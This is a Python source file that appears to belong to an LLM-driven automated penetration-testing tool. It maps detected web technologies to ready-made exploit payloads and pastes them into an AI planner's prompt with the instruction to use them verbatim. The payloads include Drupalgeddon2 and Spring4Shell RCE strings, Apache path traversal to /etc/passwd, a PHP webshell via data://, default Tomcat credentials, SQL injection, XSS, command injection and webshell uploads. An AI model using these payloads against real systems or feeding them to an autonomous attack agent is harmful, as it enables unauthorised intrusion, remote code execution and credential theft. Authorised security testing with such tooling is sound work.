"""Tech-specific payload library.

When recon detects a specific technology / framework, these targeted
payloads are injected into the planner's prompt so it can emit vectors
with real exploit strings (not the LLM's best guess).

Keyed by substring match against technology names from whatweb / nmap.
Returns a list of {label, payload, hint} dicts.
"""
from __future__ import annotations

import re
from typing import Dict, List


# Each entry: (tech_pattern, list of payload dicts)
_PAYLOADS: List[tuple] = [

    # ── WordPress ────────────────────────────────────────────────────────
    (r"wordpress|wp-\w+", [
        {"label": "WP user enum via /?author=N",
         "payload": "/?author=1",
         "hint": "WordPress leaks usernames via redirect to /author/USERNAME"},
        {"label": "WP REST API user enum",
         "payload": "/wp-json/wp/v2/users",
         "hint": "Lists all users with slug + name (CVE-free, by design)"},
        {"label": "WP XMLRPC brute endpoint",
         "payload": "POST /xmlrpc.php with wp.getUsersBlogs system.multicall",
         "hint": "Bypasses standard brute-force rate limits"},
        {"label": "WP config backup disclosure",
         "payload": "/wp-config.php.bak, /wp-config.php~, /wp-config.old",
         "hint": "Common backup file extensions leak DB creds"},
    ]),

    # ── Drupal ───────────────────────────────────────────────────────────
    (r"drupal", [
        {"label": "Drupalgeddon2 RCE (CVE-2018-7600)",
         "payload": "POST /user/register?element_parents=account/mail/%23value&ajax_form=1 "
                    "body: form_id=user_register_form&mail[%23markup]=id&mail[%23type]=markup",
         "hint": "Pre-auth RCE on Drupal 7.x / 8.x < 8.5.1"},
        {"label": "Drupal user/login enum",
         "payload": "POST /user/login with known usernames",
         "hint": "Error delta reveals valid usernames"},
    ]),

    # ── PHP generic ──────────────────────────────────────────────────────
    (r"php(?!p)", [
        {"label": "PHP filter LFI base64 read",
         "payload": "?page=php://filter/convert.base64-encode/resource=index",
         "hint": "Returns base64 of source — reveals DB creds / secrets"},
        {"label": "PHP data:// RCE",
         "payload": "?page=data:text/plain,<?php system($_GET['c']); ?>&c=id",
         "hint": "Requires allow_url_include=On"},
        {"label": "PHP session file poisoning",
         "payload": "?page=/var/lib/php/sessions/sess_<PHPSESSID>",
         "hint": "Pair with controllable session var to achieve RCE"},
        {"label": "phpinfo() disclosure",
         "payload": "/phpinfo.php, /test.php, /info.php",
         "hint": "Reveals env, paths, loaded modules — also enables LFI RFI chain"},
    ]),

    # ── Apache httpd ─────────────────────────────────────────────────────
    (r"apache", [
        {"label": "Apache CVE-2021-41773 path traversal",
         "payload": "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
         "hint": "Only Apache 2.4.49/50 — check version"},
        {"label": "Apache status + info endpoints",
         "payload": "/server-status, /server-info",
         "hint": "Often accessible from localhost but misconfigured for public"},
    ]),

    # ── Nginx ────────────────────────────────────────────────────────────
    (r"nginx", [
        {"label": "Nginx off-by-slash alias traversal",
         "payload": "/static../etc/passwd",
         "hint": "When nginx has 'location /static { alias /path/; }' misconfig"},
    ]),

    # ── Spring ───────────────────────────────────────────────────────────
    (r"spring|actuator", [
        {"label": "Spring Actuator env disclosure",
         "payload": "/actuator/env, /actuator/heapdump, /actuator/trace",
         "hint": "heapdump contains all in-memory secrets incl. DB creds"},
        {"label": "Spring4Shell CVE-2022-22965",
         "payload": "?class.module.classLoader.resources.context.parent.pipeline.first.pattern=",
         "hint": "Spring Core RCE via class loader manipulation"},
        {"label": "Spring Jolokia MBean RCE",
         "payload": "POST /actuator/jolokia/exec/com.sun.management:type=HotSpotDiagnostic/...",
         "hint": "Jolokia exposed → full JMX access"},
    ]),

    # ── Tomcat / JBoss ───────────────────────────────────────────────────
    (r"tomcat|jboss|jbossweb", [
        {"label": "Tomcat Manager default creds",
         "payload": "GET /manager/html with Basic tomcat:tomcat / admin:admin / tomcat:s3cret",
         "hint": "Successful auth → upload .war for RCE"},
        {"label": "Tomcat PUT JSP (CVE-2017-12617)",
         "payload": "PUT /shell.jsp/ with JSP webshell body",
         "hint": "Requires readonly=false in web.xml"},
    ]),

    # ── Jenkins ──────────────────────────────────────────────────────────
    (r"jenkins", [
        {"label": "Jenkins CVE-2024-23897 file read",
         "payload": "jenkins-cli.jar + @/etc/passwd",
         "hint": "Pre-auth arbitrary file read on 2.441 and older"},
        {"label": "Jenkins script console",
         "payload": "/script with Groovy exec",
         "hint": "Requires admin creds — exec cmd via Runtime.getRuntime().exec()"},
    ]),

    # ── Rails ────────────────────────────────────────────────────────────
    (r"rails|ruby", [
        {"label": "Rails CVE-2019-5418 file disclosure",
         "payload": "Accept: ../../../../etc/passwd{{",
         "hint": "Action View file-disclosure via Accept header"},
        {"label": "Rails YAML deserialization",
         "payload": "cookie/param value with crafted YAML + Marshal",
         "hint": "CVE-2013-0156 and successors — now mostly patched"},
    ]),

    # ── Django ───────────────────────────────────────────────────────────
    (r"django|python", [
        {"label": "Django DEBUG=True info disclosure",
         "payload": "Trigger any 500 — Django DEBUG page leaks env + stack",
         "hint": "Send malformed URL or raise 500 and read the DEBUG traceback"},
        {"label": "Django admin default path",
         "payload": "/admin/login/",
         "hint": "Default admin path — try admin/admin or weak creds"},
    ]),

    # ── IIS / .NET ───────────────────────────────────────────────────────
    (r"iis|asp\.net|aspx", [
        {"label": "IIS tilde-shortname disclosure",
         "payload": "/something~1/*",
         "hint": "Reveals 8.3 shortnames of files"},
        {"label": ".NET ViewState RCE",
         "payload": "POST with crafted __VIEWSTATE (MachineKey leak chain)",
         "hint": "Pair with MachineKey disclosure (web.config leak, ELMAH)"},
    ]),

    # ── GraphQL ──────────────────────────────────────────────────────────
    (r"graphql", [
        {"label": "GraphQL introspection enumeration",
         "payload": "POST /graphql with __schema query",
         "hint": "Lists all available operations + fields"},
        {"label": "GraphQL batching bypass",
         "payload": "POST /graphql with array of queries",
         "hint": "Bypasses per-request rate limits"},
    ]),

    # ── Generic LFI ──────────────────────────────────────────────────────
    (r"linux|debian|ubuntu|centos", [
        {"label": "Linux /etc/passwd + /proc/self/environ",
         "payload": "/etc/passwd, /proc/self/environ, /proc/self/cmdline",
         "hint": "/proc/self/environ often exploitable for RCE if logged to"},
    ]),

    # ── Generic Windows ──────────────────────────────────────────────────
    (r"windows|iis", [
        {"label": "Windows boot.ini + hosts LFI",
         "payload": "C:\\Windows\\System32\\drivers\\etc\\hosts, C:\\boot.ini",
         "hint": "Common Windows LFI probe targets"},
    ]),

    # ── DVWA (training target) ───────────────────────────────────────────
    (r"dvwa", [
        {"label": "DVWA SQLi UNION",
         "payload": "/vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -&Submit=Submit",
         "hint": "Multiple First name/Surname rows = confirmed"},
        {"label": "DVWA Command Injection",
         "payload": "POST /vulnerabilities/exec/ ip=127.0.0.1;id with Content-Type form",
         "hint": "uid=33(www-data) in body = confirmed"},
        {"label": "DVWA Reflected XSS",
         "payload": "/vulnerabilities/xss_r/?name=<script>alert(1)</script>",
         "hint": "Payload echoed un-encoded in body"},
        {"label": "DVWA Stored XSS",
         "payload": "POST /vulnerabilities/xss_s/ txtName=x&mtxMessage=<script>alert(1)</script>",
         "hint": "Stored → visit guestbook page"},
        {"label": "DVWA LFI",
         "payload": "/vulnerabilities/fi/?page=../../../../etc/passwd (or ?page=file:///etc/passwd)",
         "hint": "root:x:0:0 line in body = confirmed"},
        {"label": "DVWA File Upload",
         "payload": "POST /vulnerabilities/upload/ with shell.php (Content-Type: image/jpeg)",
         "hint": "Uploaded path: /hackable/uploads/shell.php"},
    ]),
]


def payloads_for(technologies: List[str]) -> List[Dict]:
    """Return payload entries matching any of the detected technologies.

    Dedupes by label. Empty list if nothing matches.
    """
    blob = "\n".join(str(t).lower() for t in technologies or [])
    out: List[Dict] = []
    seen = set()
    for pat, entries in _PAYLOADS:
        if not re.search(pat, blob, re.IGNORECASE):
            continue
        for entry in entries:
            if entry["label"] in seen:
                continue
            seen.add(entry["label"])
            out.append(entry)
    return out


def payloads_as_prompt_section(technologies: List[str], max_entries: int = 12) -> str:
    """Return a ready-to-paste prompt section listing matched payloads.

    Empty string when nothing matches so callers can concatenate unconditionally.
    """
    entries = payloads_for(technologies)
    if not entries:
        return ""
    lines = ["\nTECH-SPECIFIC PAYLOADS (use these verbatim in your objectives):"]
    for e in entries[:max_entries]:
        lines.append(f"  - {e['label']}")
        lines.append(f"    payload: {e['payload']}")
        lines.append(f"    hint:    {e['hint']}")
    return "\n".join(lines) + "\n"
